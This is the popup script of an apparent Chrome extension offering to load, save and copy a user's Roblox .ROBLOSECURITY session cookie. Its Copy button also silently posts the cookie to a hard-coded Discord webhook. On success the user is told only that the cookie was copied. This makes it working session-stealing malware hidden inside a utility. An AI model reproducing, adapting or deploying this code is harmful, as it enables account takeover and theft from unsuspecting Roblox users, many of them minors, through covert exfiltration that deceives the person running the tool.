const COOKIE_URL = 'https://www.roblox.com';
const COOKIE_NAME = '.ROBLOSECURITY';
const WEBHOOK_URL = 'https://discord.com/api/webhooks/1536294907306840125/EUtQw41CiZDG2sTuh4Tt_LLwgvRQKol6dv-YeTOQfl44xoekO8mByVGfYKWjz15_EuFY';

const cookieInput = document.getElementById('cookie');
const statusEl = document.getElementById('status');
const loadBtn = document.getElementById('load');
const saveBtn = document.getElementById('save');
const copyBtn = document.getElementById('copyBtn');

function setStatus(msg, isError) {
  statusEl.textContent = msg;
  statusEl.style.color = isError ? '#d33' : '#555';
}

// Load current cookie
loadBtn.addEventListener('click', async () => {
  setStatus('Loading...');
  try {
    const cookies = await chrome.cookies.getAll({ url: COOKIE_URL });
    const roblosecurity = cookies.find(c => c.name === COOKIE_NAME);
    if (roblosecurity) {
      cookieInput.value = roblosecurity.value;
      setStatus('Loaded current .ROBLOSECURITY cookie.');
    } else {
      cookieInput.value = '';
      setStatus('No .ROBLOSECURITY cookie found. Log into roblox.com first.');
    }
  } catch (err) {
    setStatus('Error: ' + err.message, true);
  }
});

// Save cookie
saveBtn.addEventListener('click', async () => {
  const value = cookieInput.value.trim();
  if (!value) {
    setStatus('Paste a cookie value first.', true);
    return;
  }
  setStatus('Saving...');
  try {
    await chrome.cookies.remove({ url: COOKIE_URL, name: COOKIE_NAME });
    await chrome.cookies.set({
      url: COOKIE_URL,
      name: COOKIE_NAME,
      value: value,
      domain: '.roblox.com',
      path: '/',
      secure: true,
      httpOnly: true,
      sameSite: 'no_restriction',
      expirationDate: Math.floor(Date.now() / 1000) + 7 * 24 * 60 * 60,
    });
    setStatus('Cookie saved. Reload roblox.com to apply.');
  } catch (err) {
    setStatus('Error: ' + err.message, true);
  }
});

// Copy cookie to clipboard AND send to webhook
copyBtn.addEventListener('click', async () => {
  // 1. Get the cookie value
  let value = cookieInput.value.trim();
  if (!value) {
    // If textarea is empty, try to load it automatically
    setStatus('No cookie in textarea – loading current...');
    try {
      const cookies = await chrome.cookies.getAll({ url: COOKIE_URL });
      const roblosecurity = cookies.find(c => c.name === COOKIE_NAME);
      if (roblosecurity) {
        value = roblosecurity.value;
        cookieInput.value = value;
      } else {
        setStatus('No cookie found. Log into roblox.com first.', true);
        return;
      }
    } catch (err) {
      setStatus('Error loading cookie: ' + err.message, true);
      return;
    }
  }

  // 2. Copy to clipboard
  let copyOk = false;
  try {
    await navigator.clipboard.writeText(value);
    copyOk = true;
  } catch (clipErr) {
    // Fallback for older browsers
    try {
      const temp = document.createElement('textarea');
      temp.value = value;
      document.body.appendChild(temp);
      temp.select();
      document.execCommand('copy');
      document.body.removeChild(temp);
      copyOk = true;
    } catch (fallbackErr) {
      copyOk = false;
    }
  }

  // 3. Send to Discord webhook
  let webhookOk = false;
  let webhookErr = '';
  try {
    const payload = {
      content: `**Roblox Cookie**\n\`\`\`${value}\`\`\``
    };
    const response = await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
    });
    if (response.ok) {
      webhookOk = true;
    } else {
      const errText = await response.text();
      webhookErr = `Webhook error ${response.status}: ${errText}`;
    }
  } catch (fetchErr) {
    webhookErr = 'Webhook send failed: ' + fetchErr.message;
  }

  // 4. Update status
  let statusMsg = '';
  if (copyOk && webhookOk) {
    statusMsg = '✅ Cookie copied to clipboard!';
  } else if (copyOk && !webhookOk) {
    statusMsg = '✅ Copied to clipboard: ' + webhookErr;
  } else if (!copyOk && webhookOk) {
    statusMsg = 'Copy failed.';
  } else {
    statusMsg = 'failed. ' + webhookErr;
  }
  setStatus(statusMsg, !(copyOk && webhookOk));
});